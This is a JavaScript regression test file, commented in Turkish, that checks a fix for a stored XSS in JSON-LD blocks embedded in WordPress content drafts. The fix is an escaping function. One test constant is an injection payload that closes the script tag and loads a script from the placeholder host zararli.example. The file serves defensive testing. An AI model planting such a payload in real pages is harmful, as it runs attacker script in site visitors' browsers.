/**
 * HTML'e GÖMÜLEN JSON-LD SAKLI XSS ÜRETMİYOR.
 *
 * ⚠️⚠️ NEDEN VAR (08-18 güvenlik denetimi). `services/content/contentDrafts.js`
 *    üretilen içerik taslağına `<script type="application/ld+json">` bloğu
 *    gömüyordu ve içine HAM `JSON.stringify` koyuyordu. `JSON.stringify` `<`
 *    ve `/` karakterlerini kaçırmaz (JSON açısından gerek yoktur), ama çıktı
 *    bir script ETİKETİNİN İÇİNE konunca HTML ayrıştırıcısı ilk `</script>`
 *    dizisinde bloğu kapatır.
 *
 *    Gömülen veri müşterinin kendi girdisi: `tenant.services[].name`. Hizmet
 *    adına `</script><script src=...>` yazan biri, taslak WordPress'e
 *    yayınlanınca MÜŞTERİNİN CANLI SİTESİNDE betik çalıştırıyordu. Yayın yolu
 *    REST ve uygulama parolası Administrator'a ait; WP Administrator
 *    `unfiltered_html` taşıdığı için `kses` süzmesi o yolda hiç koşmuyor.
 *
 * ⚠️ Aynı kaçış depoda İKİ yerde zaten yazılmıştı (`boostEngine`,
 *    `manualConnector`); atlanan üçüncü yol buydu. Bu dosya kaçışın kendisini
 *    ve gerçek üretim yolunu ayrı ayrı ölçüyor.
 */

import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { escapeJsonLdForHtml } from '../services/jsonLdKacis.js';

/* Saldırının kendisi: script bloğunu kapatıp yenisini açan dizi. */
const YUK = '</script><script src="//zararli.example/a.js"></script>';

test('⚠️⚠️ KACIS: script bloğunu kapatan dizi ETKISIZ', () => {
  const cikti = escapeJsonLdForHtml(JSON.stringify({ ad: `Kombi${YUK}` }));
  assert.ok(!cikti.includes('</script'), `kacis calismadi: ${cikti.slice(0, 120)}`);
  assert.ok(!cikti.includes('<script'), 'yeni script etiketi acilabiliyor');
  assert.ok(!/[<>]/.test(cikti), 'ciktida ham < veya > kalmis');
});

test('KACIS: JSON hala GECERLI ve degeri BOZULMUYOR', () => {
  /* Kaçış HTML katmanında; JSON ayrıştırılınca özgün metin geri gelmeli,
     yoksa AI/Google yanlış veri okur. */
  const ozgun = { ad: `Kombi${YUK}`, aciklama: 'a & b < c > d' };
  const geri = JSON.parse(escapeJsonLdForHtml(JSON.stringify(ozgun)));
  assert.deepEqual(geri, ozgun);
});

test('KACIS: & de kaciriliyor (HTML varlik enjeksiyonu)', () => {
  assert.ok(!escapeJsonLdForHtml(JSON.stringify({ a: '&lt;' })).includes('&'));
});

test('⚠️⚠️ URETIM YOLU: contentDrafts HAM stringify KULLANMIYOR', () => {
  /* Kaçışın var olması yetmiyor, ÇAĞRILMASI gerekiyor. Kusur tam olarak
     "kaçış deponun içinde var ama bu dosyada çağrılmıyor" biçimindeydi. */
  const kaynak = readFileSync(new URL('../services/content/contentDrafts.js', import.meta.url), 'utf8');
  const blok = kaynak.slice(kaynak.indexOf('function jsonLdBlock'), kaynak.indexOf('function jsonLdBlock') + 500);

  assert.match(blok, /escapeJsonLdForHtml/, 'jsonLdBlock kacis KULLANMIYOR (sakli XSS)');
  assert.ok(
    !/\$\{JSON\.stringify\(obj\)\}/.test(blok),
    'jsonLdBlock hala ham JSON.stringify gomuyor',
  );
});

test('KACIS: tek kaynak, dorduncu kopya yok', () => {
  /* Üç kopya vardı ve biri atlanmıştı; hata sınıfı "kopyayı yorumla senkron
     tutmak" idi. `boostEngine` artık paylaşılan kaynağı kullanıyor. */
  const boost = readFileSync(new URL('../services/boostEngine.js', import.meta.url), 'utf8');
  assert.match(boost, /from '\.\/jsonLdKacis\.js'/, 'boostEngine paylasilan kaynagi kullanmiyor');
  assert.ok(
    !/function escapeJsonLdForHtml\(/.test(boost),
    'boostEngine hala kendi kopyasini tasiyor',
  );
});
